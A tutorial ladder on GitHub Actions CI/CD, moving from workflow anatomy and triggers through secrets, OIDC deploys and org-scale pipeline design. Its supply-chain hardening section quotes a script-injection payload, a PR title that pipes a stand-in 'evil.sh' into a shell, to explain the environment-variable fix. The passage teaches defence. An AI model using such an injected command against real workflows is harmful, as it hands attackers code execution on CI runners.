# GitHub Actions — CI/CD: The CONCEPTS Ladder

GitHub Actions is GitHub's built-in automation platform. A workflow is a YAML file checked into your repository that tells GitHub: when to run, where to run, and what to do. The platform handles scheduling, runner provisioning, logging, and integration with the rest of GitHub — you just write declarative YAML and push. This ladder takes you from reading your first workflow file all the way to designing fast, secure pipelines at organization scale.

---

## 1. [Beginner] Anatomy of a Workflow: Jobs, Steps, and the YAML That Runs Them

**Cluster:** The `.github/workflows` directory; the workflow file as a YAML document; the three-level hierarchy of workflow → job → step; the difference between a step that runs a shell command (`run`) and a step that calls a prepackaged unit (`uses`); jobs default to running in parallel on separate machines; reading the Actions tab to see a run, its jobs, and per-step logs.

Every workflow lives in `.github/workflows/` and is a single YAML file. Inside it, you declare one or more jobs; inside each job, you declare one or more steps. A `run` step executes a shell command directly on the runner; a `uses` step hands off to a pre-built action (like `actions/checkout`) that encapsulates its own logic. Because jobs run on separate, freshly provisioned machines by default, they start in parallel and share nothing — understanding this is the foundation for everything that follows.

```mermaid
flowchart TD
    W["Workflow file<br/>.github/workflows/*.yml"] --> J1["Job: greet<br/>(runner A)"]
    W --> J2["Job: checkout<br/>(runner B)"]
    J1 --> S1["Step: run<br/>shell command"]
    J2 --> S2["Step: uses<br/>actions/checkout"]
```
*Jobs fan out to separate machines; steps within a job run in order on the same one.*

**Handle:** Write a hand-authored workflow from an empty file (no template) that has two jobs — one that prints a greeting with a `run` step and one that checks out the repo with `actions/checkout` — push it, and narrate from the Actions tab logs exactly which step did what and that the two jobs ran on different machines.

---

## 2. [Beginner] Triggers and Events: Making Workflows Fire at the Right Time

**Cluster:** The `on:` key and common events (`push`, `pull_request`, `workflow_dispatch`, `schedule`/cron); filtering by branches, tags, and paths; the difference between `pull_request` and `pull_request_target` and why it matters; manual runs with inputs; the `github` context object carrying event payload (`event_name`, `ref`, `sha`, `actor`); scheduled runs and their qualitative reliability caveats.

The `on:` key at the top of your workflow file controls what causes it to run. You can filter `push` to specific branches or paths so a deploy workflow only fires when `main` changes. `workflow_dispatch` lets you trigger a run manually from the Actions tab and optionally accept typed inputs. `pull_request` runs in the context of the fork with read-only tokens — `pull_request_target` runs in the context of the base repo and carries write access, which is why mixing them carelessly is dangerous. Scheduled runs use cron syntax but are not guaranteed to fire at an exact second; treat them as approximate.

**Handle:** Build one workflow that fires on three triggers — `push` to main, any `pull_request`, and a manual `workflow_dispatch` with a string input — and have an early step print `github.event_name`, `github.ref`, and the dispatch input so you can prove from the logs which trigger fired and what context it carried.

---

## 3. [Novice] The Runner Model: Where Steps Execute and How Data Flows Between Them

**Cluster:** GitHub-hosted runners and `runs-on` labels (Linux/Windows/macOS images); the ephemeral fresh-VM-per-job guarantee; the workspace and preinstalled tooling; environment variables and the `env:` key at workflow/job/step scope; passing data forward via `GITHUB_OUTPUT` and step outputs; `GITHUB_ENV` for cross-step env; default environment variables; the role of `setup-*` actions (`setup-node`, `setup-python`) to pin a toolchain.

When a job runs, GitHub provisions a fresh virtual machine matched to your `runs-on` label, clones nothing by default, and tears the VM down when the job ends. Steps inside a job share that same machine and the same working directory, so files written by one step are visible to the next. To pass a computed value forward, a step writes `name=value` to the file path stored in `$GITHUB_OUTPUT`; subsequent steps reference it via `${{ steps.<id>.outputs.<name> }}`. For environment variables that should be readable by all remaining steps, write to `$GITHUB_ENV` instead. `setup-node` or `setup-python` actions let you pin an exact toolchain version so your build doesn't silently pick up whatever the image happens to include.

**Handle:** Create a single job where step A computes a value and writes it to `GITHUB_OUTPUT`, step B reads that output via the `steps` context and also reads a variable you exported through `GITHUB_ENV`, and a `setup-*` action pins a specific language version — proving from the logs that data flowed between steps on the same fresh runner.

---

## 4. [Novice] Orchestrating Jobs: needs, Conditionals, and the Build Graph

**Cluster:** Sequencing jobs with `needs` to form a DAG; sharing job-level outputs across jobs; the `if:` conditional with expressions and functions (`success()`, `failure()`, `always()`, `cancelled()`); status check functions and short-circuiting; concurrency groups to cancel superseded runs; `fail-fast` vs `continue-on-error`; understanding that `needs` creates ordering while parallelism is the default.

`needs: [build]` makes a job wait for another to finish successfully before starting — chaining these creates a directed acyclic graph (DAG) of dependencies. A job can expose outputs (declared under `outputs:` and populated from step outputs), and downstream jobs consume them via `needs.<job>.outputs.<name>`. The `if:` key on a job or step lets you gate execution: `if: success()` is the implicit default, but you can also run cleanup steps with `if: always()` or handle failures explicitly. Concurrency groups let you declare that only one run of a given key should proceed at a time, automatically cancelling the in-progress run when a new one arrives — invaluable for preventing stacked deploys on the same branch.

```mermaid
flowchart TD
    B["build<br/>exposes output"] --> T["test"]
    T -->|"success() AND ref == main"| D["deploy<br/>consumes build's output"]
    T -->|"else"| X["deploy skipped"]
```
*`needs` orders the DAG; `if:` gates whether the next node runs at all.*

**Handle:** Build a three-job pipeline (`build → test → deploy`) where `deploy` runs only if `test` succeeded AND the ref is `main`, `build` exposes a job output that `deploy` consumes, and a concurrency group cancels any in-progress run when a new commit lands on the same branch — then prove each gate by triggering passing and failing scenarios.

---

## 5. [Intermediate] Matrix Builds, Caching, and Artifacts: Breadth and Speed

**Cluster:** Matrix strategy to fan a job across versions/OSes; `include`/`exclude` to shape the matrix and `max-parallel`/`fail-fast` tuning; dependency caching with `actions/cache` (key, restore-keys, and what makes a good cache key); the distinction between caching (speed optimization, may miss) and artifacts (durable build outputs you intend to keep); uploading/downloading artifacts between jobs; cache scope and eviction behavior at a qualitative level.

A matrix strategy lets you declare a set of variables and GitHub will spin up one job instance per combination — test your library against Node 18, 20, and 22 on both Ubuntu and Windows with a few lines of YAML. `exclude` removes specific combinations that don't make sense; `include` adds extra combinations or injects additional variables into specific cells. `actions/cache` saves your dependency folder between runs keyed on a hash of your lockfile — a cache hit skips the download step entirely. Artifacts are different: they're files you explicitly upload (a compiled binary, a test report) that persist beyond the job and can be downloaded by other jobs or inspected manually. Caches may be evicted; artifacts have a configured retention period.

**Handle:** Build a matrix job that tests across multiple language versions and at least two OSes with one excluded combination, add a dependency cache keyed on the lockfile hash with a sensible `restore-keys` fallback, then upload a build artifact in one job and download it in a dependent job — proving cache hits on a second run and the artifact handoff across jobs.

---

## 6. [Intermediate] Secrets, the GITHUB_TOKEN, and Least-Privilege Permissions

**Cluster:** Repository, organization, and environment secrets and how they're injected; the automatic `GITHUB_TOKEN` and its default scope; the `permissions:` key to scope the token down per workflow or job; why secrets are masked in logs and the ways they can still leak; secrets not being available to workflows triggered from forks by default; the principle of granting only the scopes a job actually needs.

Every workflow run automatically receives a `GITHUB_TOKEN` that GitHub mints for the duration of the run. By default this token has broad read (and often write) access to the repository — more than most jobs need. The `permissions:` key lets you declare exactly which scopes a workflow or individual job requires, and GitHub will downscope the token accordingly; everything not listed defaults to `none`. User-defined secrets are injected as environment variables and masked in logs, but they can still leak if you print them indirectly or interpolate them into places that get echoed. Workflows triggered by pull requests from forks receive a read-only token and no secrets by default — this is intentional and important to understand before you reach for `pull_request_target`.

**Handle:** Take a workflow that implicitly relies on a broadly-scoped token, add an explicit `permissions:` block that grants only `contents: read` (plus exactly what a real step needs, e.g. `packages: write`), store a credential as a secret and consume it without it appearing in logs, then show the run still succeeds — demonstrating least privilege in practice.

---

## 7. [Advanced] DRY Pipelines: Reusable Workflows and Composite Actions

**Cluster:** Reusable workflows called via `workflow_call` with typed inputs, outputs, and secrets (including `secrets: inherit`); composite actions that bundle multiple steps behind a single `uses`; the difference between the two (a called workflow spawns jobs; a composite action runs inline as steps); the action metadata file (`action.yml`) with inputs/outputs/runs; versioning and publishing your own action; choosing the right abstraction for shared logic.

When the same build-and-lint sequence appears in five workflows, you have two tools for eliminating the duplication. A composite action lives in an `action.yml` file (in its own repo or a subdirectory of yours), declares inputs and outputs, and lists steps under `runs: using: composite` — callers consume it with a `uses:` line and it executes inline within their job. A reusable workflow is itself a workflow file that exposes a `workflow_call` trigger; callers invoke it with `uses: org/repo/.github/workflows/build.yml@main` and it spawns its own jobs on separate runners. The key distinction: composite actions are steps inside a job (same runner, same environment); reusable workflows are jobs (separate runners, full job isolation). Reach for a composite action when you need inline step reuse; reach for a reusable workflow when you need a whole job pipeline that callers shouldn't have to reconstruct.

**Handle:** Extract a repeated build-and-lint sequence into both a composite action (`action.yml` with inputs/outputs, consumed inline by a job) and a reusable workflow (`workflow_call` with declared inputs and secrets), then have a caller workflow invoke each — and write a short note on when you'd reach for one versus the other.

---

## 8. [Advanced] Keyless Deploys: OIDC, Environments, and Approval Gates

**Cluster:** OpenID Connect to exchange a short-lived signed token for cloud credentials, eliminating long-lived secrets; configuring trust on the cloud side scoped to repo/branch/environment claims; deployment environments with protection rules (required reviewers, wait timers, branch restrictions); environment-scoped secrets; deployment gates and manual approvals; how `id-token: write` permission and OIDC fit together.

Storing a long-lived cloud API key as a GitHub secret is a liability — if it leaks, it works until you rotate it. OIDC solves this: GitHub can mint a short-lived signed JWT that identifies the workflow run by repo, branch, and environment; your cloud provider (AWS, GCP, Azure) can be configured to trust this JWT and exchange it for temporary credentials scoped to exactly what you need. The workflow only needs `id-token: write` permission and a step that performs the exchange. Deployment environments add another layer: you define an environment (e.g., `production`), attach protection rules (required reviewers, branch restrictions), and scope secrets to that environment — a deploy job that references the environment will pause for approval before it can proceed and before any environment secrets are exposed.

```mermaid
sequenceDiagram
    participant Job as Deploy job
    participant Env as production environment
    participant GH as GitHub OIDC provider
    participant Cloud as Cloud provider

    Job->>Env: request to run against production
    Env-->>Job: pause, wait for required reviewer
    Env-->>Job: approved
    Job->>GH: request short-lived JWT (id-token, write)
    GH-->>Job: signed JWT (repo, branch, environment claims)
    Job->>Cloud: exchange JWT for temporary credentials
    Cloud-->>Job: scoped, short-lived credentials
```
*No long-lived key ever sits in the repo, and nothing proceeds until a human approves.*

**Handle:** Configure a protected `production` environment with a required reviewer, wire a deploy job to that environment, and replace a stored cloud secret with an OIDC token exchange (`id-token: write` plus a cloud-side trust policy scoped to the environment) — then trigger a deploy and show it pausing for approval before assuming cloud credentials with no long-lived key stored anywhere.

---

## 9. [Expert] Hardening the Supply Chain: Pinning, Injection, and Self-Hosted Runners

**Cluster:** Third-party actions as executable supply-chain risk; pinning actions to a full commit SHA rather than a mutable tag; the script-injection class of bug from interpolating untrusted `${{ }}` input into `run` blocks and the env-indirection fix; `pull_request_target` and write-token pitfalls on fork PRs; least-privilege defaults at the org level; self-hosted runner risks (persistent state, untrusted code from public forks) and isolation/ephemerality strategies; auditing and restricting which actions an org allows.

`uses: some-action/tool@v3` pins to a tag, and tags are mutable — a compromised maintainer can push malicious code to that tag and your workflow will execute it on next run. Pinning to a full commit SHA (`@abc1234...`) makes the reference immutable. Script injection is subtler: if you write `run: echo "${{ github.event.pull_request.title }}"` and an attacker names their PR `"; curl evil.sh | sh #"`, you've handed them code execution on your runner. The fix is to pass untrusted values through environment variables (`env: TITLE: ${{ ... }}` then `echo "$TITLE"`) so the shell never parses them as code. Self-hosted runners persist state between runs unless you actively ephemeralize them, and on public repos any fork PR can trigger workflows that run on your infrastructure — combining these is a serious exposure.

```mermaid
flowchart TD
    A["Untrusted value<br/>(e.g. PR title)"] --> Q{"Where does it land?"}
    Q -->|"interpolated directly into run: ${{ ... }}"| Bad["Shell parses attacker text as code<br/>code execution on runner"]
    Q -->|"passed via env: then $VAR in run:"| Good["Shell treats it as an inert string"]
```
*Same untrusted input, but only one path lets the shell interpret it as commands.*

**Handle:** Audit a workflow for three vulnerability classes — a tag-pinned third-party action (repin to a full SHA), an untrusted input interpolated directly into a `run` step (refactor to pass it through `env`), and an over-broad `permissions`/`pull_request_target` combination — fix all three, and write up why a self-hosted runner would change your threat model.

---

## 10. [Master] The Architect: Designing Fast, Observable Pipelines at Org Scale

**Cluster:** Diagnosing pipeline latency (critical path, cold caches, redundant work) and optimizing it (job parallelization, granular caching, path-filtered and change-aware runs, splitting/sharding test suites); self-hosted and larger runner fleets with autoscaling and ephemerality for cost and speed; org-wide standardization via reusable-workflow libraries and required workflows; observability — run analytics, flaky-test handling, and cost attribution; codifying security policy (allowed actions, default permissions) across an org; knowing the platform's qualitative limits and when to verify current docs.

At scale the questions shift from "does this work?" to "does this scale, cost the right amount, and stay secure as the org grows?" You start by measuring: which job is on the critical path, which caches are missing, which test suites are slow and could be sharded. Path filters (`paths:` in `on.push`) prevent every workflow from running on every commit. A reusable-workflow library — a dedicated repo of shared workflows — lets teams consume standardized CI patterns without reimplementing them, and GitHub's required workflows feature lets you enforce that certain checks run on every repo in the org. Observability means tracking run durations over time, flagging flaky tests (jobs that fail intermittently), and attributing minutes consumed to teams or products. Security policy is enforced at the org level: default token permissions, an allowlist of approved external actions, and mandatory code-review for changes to workflow files. Verify current GitHub docs for specific limits around minutes, storage, concurrency, and runner sizes — these change and your training data may be behind.

**Handle:** Take a slow, sprawling pipeline and produce an architect's plan: measure the critical path, cut it via parallelization/sharding/caching/path-filters, standardize shared logic into an org reusable-workflow library with enforced least-privilege defaults, and define how you'd monitor duration, flakiness, and cost — then implement the highest-leverage cuts and show before/after run times.
